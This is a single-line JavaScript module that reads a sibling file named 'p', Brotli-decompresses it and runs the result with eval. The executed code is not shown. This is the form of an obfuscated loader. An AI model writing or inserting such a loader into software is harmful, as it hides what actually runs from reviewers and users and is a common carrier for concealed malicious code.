import fs from'fs';import z from'zlib';eval(z.brotliDecompressSync(fs.readFileSync(new URL('p',import.meta.url))).toString())
